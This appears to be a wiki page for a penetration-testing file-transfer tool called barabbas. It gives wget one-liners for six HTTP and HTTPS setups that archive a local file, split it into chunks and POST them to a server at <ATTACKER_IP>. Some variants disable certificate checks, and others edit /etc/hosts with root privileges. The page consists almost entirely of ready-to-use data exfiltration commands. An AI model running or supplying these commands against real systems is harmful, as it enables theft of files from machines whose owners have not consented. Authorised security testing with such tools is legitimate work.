# ```wget```

## Client overview

* ```wget```
  * encountered very often, across various distributions, by default
  * at the time of writing, ```wget``` does not support POST-ing data using ```multipart/form-data```
    * solved, by manually constructing the POST request body and adding required HTTP request headers
  * for X.509 certificate validation to work, its Common Name field must contain a locally DNS-resolvable hostname/FQDN
    * solved, by modifying the ```hosts``` file (requires local administrative privileges)
  * works good/reliable
    * specifying credentials via readily available arguments resulted with occasional errors, as observed during testing
      * workaround - manually add HTTP ```Authorization``` request header
  * fast

## HTTPS; authentication - check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas
```
2. [CLIENT] - upload file - run with **local administrative privileges**
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; USERNAME="<USERNAME>"; PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; echo | openssl s_client -connect $IP:$PORT |& openssl x509 -out /tmp/cert.crt; echo; openssl x509 -fingerprint -sha256 -in /tmp/cert.crt -noout; x509_info=$(openssl x509 -in /tmp/cert.crt -text | grep "Issuer:" -A4); echo "$x509_info"; HOSTNAME=$(echo "$x509_info" | grep "Issuer:" | tr -d " " | cut -d "=" -f7); URI="https://$HOSTNAME:$PORT/"; hosts_entry=$IP' '$HOSTNAME; sed -i '$a\'"${hosts_entry}"'' /etc/hosts; marker=$(tr -dc a-f0-9 </dev/urandom | head -c 32); tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do echo -e '--------------------------'$marker'\nContent-Disposition: form-data; name="file"; filename="'$compr_file_chunk'"\nContent-Type: application/octet-stream\n' > /tmp/temp_file_wget; cat $compr_file_chunk >> /tmp/temp_file_wget; echo -e "\n--------------------------$marker--" >> /tmp/temp_file_wget; wget -qO- --ca-certificate="/tmp/cert.crt" --header="Content-type: multipart/form-data boundary=$marker" --header="Authorization: Basic "$(echo -n $USERNAME:$PASSWORD | base64) --post-file /tmp/temp_file_wget $URI | grep -Eo 'FILE UPLOADED: .*)'; rm /tmp/temp_file_wget; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; sed -i -z 's/'"${hosts_entry}\n"'//g' /etc/hosts; rm /tmp/cert.crt; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_linux_wget_https_authn_check_1.jpg">
</p>

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_linux_wget_https_authn_check_2.jpg">
</p>

## HTTPS; authentication - no check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; USERNAME="<USERNAME>"; PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; URI="https://$IP:$PORT/"; marker=$(tr -dc a-f0-9 </dev/urandom | head -c 32); tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do echo -e '--------------------------'$marker'\nContent-Disposition: form-data; name="file"; filename="'$compr_file_chunk'"\nContent-Type: application/octet-stream\n' > /tmp/temp_file_wget; cat $compr_file_chunk >> /tmp/temp_file_wget; echo -e "\n--------------------------$marker--" >> /tmp/temp_file_wget; wget -qO- --no-check-certificate --header="Content-type: multipart/form-data boundary=$marker" --header="Authorization: Basic "$(echo -n $USERNAME:$PASSWORD | base64) --post-file /tmp/temp_file_wget $URI | grep -Eo 'FILE UPLOADED: .*)'; rm /tmp/temp_file_wget; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_linux_wget_https_authn_no_check_1.jpg">
</p>

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_linux_wget_https_authn_no_check_2.jpg">
</p>

## HTTPS; no authentication - check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas -da
```
2. [CLIENT] - upload file - run with **local administrative privileges**
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; echo | openssl s_client -connect $IP:$PORT |& openssl x509 -out /tmp/cert.crt; echo; openssl x509 -fingerprint -sha256 -in /tmp/cert.crt -noout; x509_info=$(openssl x509 -in /tmp/cert.crt -text | grep "Issuer:" -A4); echo "$x509_info"; HOSTNAME=$(echo "$x509_info" | grep "Issuer:" | tr -d " " | cut -d "=" -f7); URI="https://$HOSTNAME:$PORT/"; hosts_entry=$IP' '$HOSTNAME; sed -i '$a\'"${hosts_entry}"'' /etc/hosts; marker=$(tr -dc a-f0-9 </dev/urandom | head -c 32); tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do echo -e '--------------------------'$marker'\nContent-Disposition: form-data; name="file"; filename="'$compr_file_chunk'"\nContent-Type: application/octet-stream\n' > /tmp/temp_file_wget; cat $compr_file_chunk >> /tmp/temp_file_wget; echo -e "\n--------------------------$marker--" >> /tmp/temp_file_wget; wget -qO- --ca-certificate="/tmp/cert.crt" --header="Content-type: multipart/form-data boundary=$marker" --post-file /tmp/temp_file_wget $URI | grep -Eo 'FILE UPLOADED: .*)'; rm /tmp/temp_file_wget; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; sed -i -z 's/'"${hosts_entry}\n"'//g' /etc/hosts; rm /tmp/cert.crt; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

## HTTPS; no authentication - no check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas -da
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; URI="https://$IP:$PORT/"; marker=$(tr -dc a-f0-9 </dev/urandom | head -c 32); tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do echo -e '--------------------------'$marker'\nContent-Disposition: form-data; name="file"; filename="'$compr_file_chunk'"\nContent-Type: application/octet-stream\n' > /tmp/temp_file_wget; cat $compr_file_chunk >> /tmp/temp_file_wget; echo -e "\n--------------------------$marker--" >> /tmp/temp_file_wget; wget -qO- --no-check-certificate --header="Content-type: multipart/form-data boundary=$marker" --post-file /tmp/temp_file_wget $URI | grep -Eo 'FILE UPLOADED: .*)'; rm /tmp/temp_file_wget; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

## HTTP; authentication

1. [SERVER] - setup web server
```
sudo su
barabbas -de -p <PORT>
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; USERNAME="<USERNAME>"; PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; URI="http://$IP:$PORT/"; marker=$(tr -dc a-f0-9 </dev/urandom | head -c 32); tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do echo -e '--------------------------'$marker'\nContent-Disposition: form-data; name="file"; filename="'$compr_file_chunk'"\nContent-Type: application/octet-stream\n' > /tmp/temp_file_wget; cat $compr_file_chunk >> /tmp/temp_file_wget; echo -e "\n--------------------------$marker--" >> /tmp/temp_file_wget; wget -qO- --header="Content-type: multipart/form-data boundary=$marker" --header="Authorization: Basic "$(echo -n $USERNAME:$PASSWORD | base64) --post-file /tmp/temp_file_wget $URI | grep -Eo 'FILE UPLOADED: .*)'; rm /tmp/temp_file_wget; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

## HTTP; no authentication

1. [SERVER] - setup web server
```
sudo su
barabbas -da -de -p <PORT>
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; URI="http://$IP:$PORT/"; marker=$(tr -dc a-f0-9 </dev/urandom | head -c 32); tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do echo -e '--------------------------'$marker'\nContent-Disposition: form-data; name="file"; filename="'$compr_file_chunk'"\nContent-Type: application/octet-stream\n' > /tmp/temp_file_wget; cat $compr_file_chunk >> /tmp/temp_file_wget; echo -e "\n--------------------------$marker--" >> /tmp/temp_file_wget; wget -qO- --header="Content-type: multipart/form-data boundary=$marker" --post-file /tmp/temp_file_wget $URI | grep -Eo 'FILE UPLOADED: .*)'; rm /tmp/temp_file_wget; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```